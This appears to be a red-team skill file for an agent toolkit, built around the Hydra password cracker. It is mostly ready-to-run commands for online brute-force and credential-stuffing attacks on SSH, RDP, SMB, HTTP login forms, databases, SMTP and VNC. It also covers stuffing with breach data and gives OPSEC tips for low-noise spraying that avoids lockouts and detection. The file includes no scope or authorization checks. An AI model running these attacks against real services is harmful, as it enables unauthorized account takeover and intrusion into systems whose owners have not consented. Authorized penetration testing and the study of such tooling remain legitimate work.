---
name: "hydra-bruteforce"
description: "Online password brute-force and credential stuffing attacks against network services using Hydra."
tags: ["red-team", "credential-access", "brute-force", "network"]
---
# hydra-bruteforce
Fast parallelized online login cracker supporting 50+ protocols — SSH, RDP, FTP, HTTP, SMTP, SMB, MySQL, MSSQL, VNC, WinRM, and more.

## When to use
- "Brute force SSH" / "credential stuff web login" / "spray passwords online" / "hydra"
- Online password attacks against network services
- Credential stuffing with known password lists
- Testing default credentials against discovered services
- Last resort when offline cracking isn't applicable

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\hydra\hydra.exe`
- Or Linux: `hydra` (package manager or from GoBag)
- Wordlists: `D:\GoBag\09_SOFTWARE\Security_Tools\Wordlists\`
- ⚠️ ONLINE ATTACK — generates authentication logs on target
- ⚠️ High risk of account lockout — use cautiously, honor lockout thresholds
- Requires network access to target service

## Core commands

```powershell
# Set paths
$hydra = "D:\GoBag\09_SOFTWARE\Security_Tools\hydra\hydra.exe"
$wl_pass = "D:\GoBag\09_SOFTWARE\Security_Tools\Wordlists\rockyou.txt"
$wl_users = "D:\GoBag\09_SOFTWARE\Security_Tools\Wordlists\usernames.txt"

# --- SSH ---

# SSH brute force (single user, password list)
& $hydra -l admin -P $wl_pass ssh://192.168.1.100

# SSH with user list
& $hydra -L $wl_users -P $wl_pass ssh://192.168.1.100

# SSH with specific port
& $hydra -l root -P $wl_pass -s 2222 ssh://192.168.1.100

# --- FTP ---
& $hydra -l admin -P $wl_pass ftp://192.168.1.100

# --- RDP ---
& $hydra -l Administrator -P $wl_pass rdp://192.168.1.100 -t 4

# --- SMB (Windows login) ---
& $hydra -l Administrator -P $wl_pass smb://192.168.1.100

# --- HTTP Basic Auth ---
& $hydra -l admin -P $wl_pass http-get://192.168.1.100/protected/

# --- HTTP Form (POST) ---
# Syntax: http-post-form "path:POST_params:failure_string"
& $hydra -l admin -P $wl_pass 192.168.1.100 http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials"

# HTTP form with HTTPS
& $hydra -l admin -P $wl_pass -S 192.168.1.100 https-post-form "/login:user=^USER^&pass=^PASS^:Login failed"

# --- WinRM ---
& $hydra -l Administrator -P $wl_pass winrm://192.168.1.100

# --- MSSQL ---
& $hydra -l sa -P $wl_pass mssql://192.168.1.100

# --- MySQL ---
& $hydra -l root -P $wl_pass mysql://192.168.1.100

# --- SMTP ---
& $hydra -l user@target.com -P $wl_pass smtp://mail.target.com

# --- VNC ---
& $hydra -P $wl_pass vnc://192.168.1.100

# --- COMMON FLAGS ---
# -l <user>     Single username
# -L <file>     Username list
# -p <pass>     Single password
# -P <file>     Password list
# -C <file>     Colon-separated user:pass file
# -s <port>     Specific port
# -t <tasks>    Parallel tasks/threads (default: 16, use 4 for RDP/SMB)
# -w <ms>       Wait between attempts in ms
# -o <file>     Output results to file
# -V            Verbose (show attempts)
# -f            Stop after first valid login found
# -u            Loop users, then passwords (vs default: loop passwords per user)

# --- CREDENTIAL STUFFING ---
# Create user:pass file from breach data
# Format: user:pass (one per line)
& $hydra -C C:\temp\breach_creds.txt ssh://192.168.1.100

# --- OUTPUT ---
& $hydra -l admin -P $wl_pass ssh://192.168.1.100 -o C:\temp\hydra_results.txt -V

# --- SPEED CONTROL ---
# Slow (reduce lockout risk): -t 1 -w 3000 (1 thread, 3 second delay)
& $hydra -l Administrator -P C:\temp\spray_list.txt rdp://192.168.1.100 -t 1 -w 3000
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\hydra\`

## OPSEC notes
- EVERY attempt is logged on the target service (SSH auth.log, Windows event 4625)
- High thread counts (`-t 16+`) against SMB/RDP WILL cause lockouts
- Use `-t 1 -w 3000` (1 thread, 3s wait) for low-noise spraying
- Test with known-good credentials first to confirm form parameters
- HTTP form brute force may be rate-limited by WAF — try `-t 1`
- Account lockout is irreversible during engagement without admin access — be conservative

## Keychain keys needed
- None

## Related skills
- hashcat-crack
- john-crack
- responder-poison
- kerbrute-enum
- wordlist-rockyou
